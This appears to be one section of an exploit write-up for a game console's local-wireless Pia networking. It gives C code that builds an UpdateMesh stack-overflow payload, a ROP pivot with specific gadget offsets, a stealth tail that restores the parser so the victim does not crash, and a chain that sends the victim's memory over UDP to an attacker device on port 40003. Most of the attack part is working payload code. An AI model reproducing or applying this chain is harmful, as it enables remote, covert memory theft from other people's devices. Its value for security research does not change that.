# 03 — Clean-return ROP and arbitrary read

## Stack smash with clean return

The final UpdateMesh combo uses compact payload length `l2 = 0x70`:

```c
u8 p1[12] = SetF4...;                         // pkt8=2, pkt9=0x2c, N=0
u8 u2[0x70] = {0};
u2[0]=0x20; u2[1]=1; wr_be32(u2+4, counter);
u2[8]=2; u2[9]=0; u2[10]=1; u2[11]=28;
u8 *e = u2 + 12;
wr_le64(e + 0x00, main_base + (0x507f668ULL - 0x10ULL)); // C wrapper -> F2
wr_le64(e + 0x10, main_base + SC_COPYBUF);               // memcpy src
wr_le64(e + 0x18, main_base + 0x39c00e0ULL);             // memcpy PLT
wr_le64(e + 0x28, 0);
send_two_update_msgs(st, fd, dst, src_id, p1, 12, u2, 0x70, "CleanRop");
```

`F2` calls `memcpy(S, SC_COPYBUF, 0x70)`. `SC_COPYBUF` holds:

- `+0x60 = SC_STACK + 0x20` (becomes x29)
- `+0x68 = main + 0x49184` (pivot gadget, becomes x30)

The pivot switches `sp` to the ROP chain at `SC_STACK = main+0x4f33000` (inside the `.data` zero
gap). Frame helpers:

- `rb_g1`: pop `x25,x24,x23,x22,x21,x20,x19,x29,x30` (`G1 = main+0x5814`)
- `rb_call`: G1 frame + G2 frame (`x8val`, `a6`, `x19`) + G3 frame (`x19_entry`, `next`)
  -> `main+0x3e0a14` calls `[x8+0x428]` with `x0..x6`
- `rb_store` / `rb_load_frame` / `rb_add28` / `rb_add18` for return capture and pointer math

## Tail restoring the Pia parser

```c
// rb_clean_tail: load S from SAVE_S via OFF_LOAD (0x52ff90)
// add 0x28*3 -> S+0x78, store to SC_DYN_DST, dynamic memcpy(SC_DYN_DST, CONST, 8)
// CONST = main+0x1a80bc (parser epilogue)
// reload S, +0x28 +0x18*3 -> S+0x70, final store writes S+0x70 into its own x29 slot
// rb_store(b, 0, mb + OFF_PIVOT);
```

When the chain returns, the Pia handler restores x19..x30 from the intact parser frame and
continues with `w0=0`, so the host does not crash.

## Exfil read chain (`rb_build_read`)

```
fd = nnsocketSocket(2,2,0)         (first request only; stored in SC_FD_STRUCT via 0x16308)
host SendTo wrapper 0xba5c0(fd_struct, addr, len, inetaddr, 0)
... clean tail ...
```

`SC_INETADDR` is `{+8 = SW1 local_ip, +0x18 = 40003}`. SW1 receives the host memory contents as a
UDP packet on port 40003 (`ldn_exfil.bin` in earlier test builds). The exfil `send_aaw_batch`
rewrites the chain with 3-4× duplicate batches before each firing.
